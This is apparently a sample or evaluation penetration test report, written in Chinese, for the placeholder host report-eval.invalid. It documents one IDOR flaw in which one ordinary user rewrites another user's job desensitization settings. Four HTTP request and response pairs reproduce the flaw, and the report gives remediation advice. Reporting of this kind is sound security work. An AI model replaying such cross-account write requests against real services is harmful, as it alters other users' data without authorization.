# report-eval.invalid 渗透测试报告（2026-12-08）

报告编号 eval-unlabeled，生成于 2026-12-08 10:00

## 概况

测试对象：report-eval.invalid。本次确认问题 1 项：高危 1。

漏洞清单：

1. f_idor（高危）普通用户修改其他用户的脱敏设置

测试对象：report-eval.invalid（https://report-eval.invalid），安全评价：存在风险。

### f_idor 普通用户修改其他用户的脱敏设置

**等级与定级依据**：高危——A/B 双账号交叉证明的写越权，他人业务状态被实际更改。一句话终局危害：普通用户可修改他人作业的脱敏设置。

**类型与 CWE**：越权访问（IDOR）（CWE-639）

**影响资产**：report-eval.invalid

**漏洞URL**：
https://report-eval.invalid/api/jobs/job-a

**描述**：user-b 使用自己的身份修改了 user-a 的作业 job-a：修改后 user-a 回读显示 selectedTypes 从空变为 name、state 从 WAITING 变为 SUCCESS、formalAvailable 变为 true；未提供身份的相同请求返回 401。作业修改接口未按资源归属校验写请求，普通用户可以变更他人作业的业务状态。

**测试账号与会话上下文**：user-a（受害者视角）与 user-b（攻击者视角）均为项目自建的普通测试账号，双账号互相隔离；作业编号 job-a 来自项目交接记录。

**复现步骤**

**步骤 1：以 user-a 身份建立 job-a 基线**

两个普通用户已登录；作业 job-a 尚未选择敏感类型

```http
GET /api/jobs/job-a HTTP/1.1
Host: report-eval.invalid
X-Eval-Actor: user-a
Content-Length: 0
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 92

{"id":"job-a","owner":"user-a","selectedTypes":[],"state":"WAITING","formalAvailable":false}
```

证据：[E01-request.txt](evidence/E01-request.txt)、[E01-response.txt](evidence/E01-response.txt)

**步骤 2：以 user-b 身份修改 job-a 的脱敏设置**

user-b 使用自己的会话与身份

```http
POST /api/jobs/job-a/types HTTP/1.1
Host: report-eval.invalid
X-Eval-Actor: user-b
Content-Type: application/json
Content-Length: 26

{"selectedTypes":["name"]}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 11

{"ok":true}
```

证据：[E02-request.txt](evidence/E02-request.txt)、[E02-response.txt](evidence/E02-response.txt)

**步骤 3：以 user-a 身份回读确认修改生效**

```http
GET /api/jobs/job-a HTTP/1.1
Host: report-eval.invalid
X-Eval-Actor: user-a
Content-Length: 0
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 97

{"id":"job-a","owner":"user-a","selectedTypes":["name"],"state":"SUCCESS","formalAvailable":true}
```

证据：[E03-request.txt](evidence/E03-request.txt)、[E03-response.txt](evidence/E03-response.txt)

**步骤 4：否定对照：不提供身份的相同修改被拒**

同一条修改请求去掉身份标记，排除接口对任何人都可写的解释

```http
POST /api/jobs/job-a/types HTTP/1.1
Host: report-eval.invalid
Content-Type: application/json
Content-Length: 26

{"selectedTypes":["name"]}
```

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Content-Length: 35

{"error":"authentication_required"}
```

证据：[E04-request.txt](evidence/E04-request.txt)、[E04-response.txt](evidence/E04-response.txt)

**危害**：
1. 他人作业的脱敏设置被普通用户改写：selectedTypes 从空变为 name，state 从 WAITING 变为 SUCCESS，formalAvailable 变为 true
2. 修改真实生效且经 user-a 回读确认，业务状态被越权变更

**修复建议**：
1. 修改类接口按资源归属校验：user-b 对 job-a 的写请求应返回 403
2. 为作业修改接口补归属断言的回归用例

**核验记录**：pass。没有取得正式文件正文，是否实际漏脱敏未验证；没有测试批量编号枚举或其他状态的作业。
```
GET /api/jobs/job-a HTTP/1.1
```

## 附录：复验说明

user-a（受害者视角）与 user-b（攻击者视角）均为项目自建的普通测试账号，双账号互相隔离；作业编号 job-a 来自项目交接记录。
